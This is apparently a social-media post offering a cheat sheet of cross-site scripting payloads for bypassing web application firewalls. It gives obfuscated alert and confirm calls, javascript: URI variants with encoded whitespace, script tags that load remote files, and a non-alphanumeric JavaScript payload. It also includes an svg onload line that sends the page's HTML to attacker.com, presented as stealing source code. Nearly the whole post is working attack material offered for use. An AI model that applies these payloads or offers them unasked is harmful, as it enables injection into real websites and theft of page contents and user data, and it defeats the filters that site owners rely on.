# https://x.com/Zerodaylabowner [27 Nov 2026]

## XSS WAF BYPASS Payloads - 1
Blocked:

```
alert(1337)
window'alert'
window'a'+'lert'
```

Bypass URL Encoded:
```
window[%27a%27][0]%252b%27lert%27
```

Bypass in JS code:
```
window['a'][0] + 'lert'
```

## WAF Bypass - 2

```
'';!--"<XSS>=&{()}
<IMG SRC="javascript:alert('XSS');">
<IMG SRC="jav&#x09;ascript:alert('XSS');">
<IMG SRC="jav&#x0A;ascript:alert('XSS');">
<IMG SRC="jav&#x0D;ascript:alert('XSS');">
<INPUT TYPE="IMAGE" SRC="javascript:alert('XSS');">
<svg/onload=(((confirm(1))))>
confirm()
confirm``
(confirm``)
{confirm``}
[confirm``]
(((confirm)))``
co\u006efirm()
new class extends confirm``{}
[8].find(confirm)
[8].map(confirm)
[8].some(confirm)
[8].every(confirm)
[8].filter(confirm)
[8].findIndex(confirm)
```

No HTML events:

```
<script>alert(1)//
<script>alert(1)<!--
<script>alert(1)%0A-->
<script src=data:,alert(1)>
<script src=//HOST/FILE>
<script src=https:DOMAIN/FILE>
<svg><script xlink:href=//HOST/FILE>
<svg><script xlink:href=https:DOMAIN/FILE>
<svg><script xlink:href=data:,alert(1)>
<svg/onload=(confirm(1))>
<svg/onload=confirm(1)>
```

Stealing the source code without triggering browser restrictions:

```
<svg/onload="(new Image()).src='//attacker.com/'%2Bdocument.documentElement.innerHTML">
```

Non alphanumeric alert() payload:

```
Ð=[],Ř=+!+Ð,ˍ=Ř+Ř+Ř,Š=!!Ð+Ð,Ť=!Ð+Ð,Ǎ=(!Ð+{})[Ř+[+Ð]],Č=(Ð+{})[Ř],Ȟ=Š[Ř],Ě=Š[+Ð],_=Ť[ˍ]+Č+Ȟ+Ě,ǰ=Ð[_]+Ð,š=Ð[Ð]+Ð,Ð[_][Ǎ+Č+(š)[Ř]+Ť[ˍ]+Ě+Ȟ+(š)[+Ð]+Ǎ+Ě+Č+Ȟ](Ť[Ř]+Ť[Ř+Ř]+Š[ˍ]+Ȟ+Ě+ǰ[Ř+[ˍ]]+ǰ[Ř+[ˍ+Ř]])()
```
